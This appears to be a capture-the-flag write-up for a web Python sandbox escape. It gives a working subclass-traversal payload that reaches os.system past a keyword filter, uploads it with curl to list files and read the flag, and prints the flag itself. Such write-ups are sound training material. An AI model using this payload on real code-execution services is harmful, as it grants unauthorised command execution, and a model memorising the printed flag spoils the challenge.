# Challenge: AncientPY — Web PyJail Escape
**Difficulty:** Hard
**Category:** Web + Python Sandbox Escape + File System Enumeration

---

## 🚀 Step-by-Step Exploitation

### 🔹 Step 1 — Access the Web Portal

**1.1** Navigate to the target:
```
http://<IP>:8002/
```

**1.2** Observe the interface:
- IAF-CSRT Python Code Sandbox Runtime Terminal
- Upload page at `/upload` accepts `.py` file submissions
- Results are returned at `/submit`
- The portal mentions: *"code cannot import libraries or use some keywords"*

---

### 🔹 Step 2 — Understand the Sandbox Restrictions

**2.1** Examine the challenge source (or `/debug` if exposed):

The app blocks the following keywords at parse time:
```
__import__, globals, locals, __builtins__, dir, eval, exec,
breakpoint, callable, classmethod, compile, staticmethod, sys,
__importlib__, delattr, getattr, setattr, hasattr, open
```

**2.2** Key observations:
- `import` statements are blocked via regex
- Blocked keywords are matched against cleaned code (comments and strings stripped)
- **`__class__`, `__base__`, `__subclasses__`** are NOT blocked
- **`__init__`, `__globals__`** are NOT blocked
- This is a classic **PyJail** scenario in web form

💡 **Insight:** We can traverse the Python class hierarchy to access `os` module already loaded in memory — without using `import`

---

### 🔹 Step 3 — Craft the PyJail Escape Payload

**3.1** The standard PyJail subclass traversal payload:
```python
print(dict.__class__.__base__.__subclasses__()[130].__init__.__globals__["sys"].modules["os"].system("ls -la"))
```

**3.2** How it works:
- `dict.__class__` → `type`
- `type.__base__` → `object`
- `object.__subclasses__()` → list of ALL classes loaded in memory
- `[130]` → a class whose `__init__` has `sys` in its `__globals__`
- `.__globals__["sys"].modules["os"]` → the `os` module already imported by Flask/Gunicorn
- `.system("ls -la")` → runs shell command

💡 **Note:** Index `130` may vary by Python version. If it fails, iterate:
```python
for i,c in enumerate(object.__subclasses__()):
    try:
        if "sys" in c.__init__.__globals__:
            print(i, c)
    except: pass
```

**3.3** Save payload as `exploit.py` and upload via the web form

---

### 🔹 Step 4 — Enumerate the File System

**4.1** Upload `exploit.py` with `ls -la` command:
```python
print(dict.__class__.__base__.__subclasses__()[130].__init__.__globals__["sys"].modules["os"].system("ls -la"))
```

**4.2** Server output reveals directory listing:
```
app.py
Dockerfile
flag-f5740e81-d6f6-44cc-978f-015718654d70.txt   ← Random UUID flag file!
run.sh
Solution
static
templates
uploads
0
```

🎯 **Critical Finding:** `run.sh` renamed `flag.txt` to `flag-<random-uuid>.txt` at startup — we must enumerate first to find the real filename

---

### 🔹 Step 5 — Read the Flag

**5.1** Update payload to `cat` the discovered flag file:
```python
print(dict.__class__.__base__.__subclasses__()[130].__init__.__globals__["sys"].modules["os"].system("cat flag-f5740e81-d6f6-44cc-978f-015718654d70.txt"))
```

**5.2** Server output:
```
flag{4nc13nt_py_j41l_3sc4p3d}
```

🏁 **Flag obtained!**

---

## 📋 Quick Reference: Full Exploit Chain

```bash
# Step 1: Create payload file — ls to enumerate
cat > exploit_ls.py << 'EOF'
print(dict.__class__.__base__.__subclasses__()[130].__init__.__globals__["sys"].modules["os"].system("ls -la"))
EOF

# Step 2: Upload via curl
curl -s -X POST http://<IP>:8002/submit \
  -F "file=@exploit_ls.py"
# → Find flag-<uuid>.txt filename in output

# Step 3: Create cat payload with discovered filename
cat > exploit_cat.py << 'EOF'
print(dict.__class__.__base__.__subclasses__()[130].__init__.__globals__["sys"].modules["os"].system("cat flag-<uuid>.txt"))
EOF

# Step 4: Upload and get flag
curl -s -X POST http://<IP>:8002/submit \
  -F "file=@exploit_cat.py"
# → flag{4nc13nt_py_j41l_3sc4p3d}
```

---

## 🏁 Final Flag

```
flag{4nc13nt_py_j41l_3sc4p3d}
```
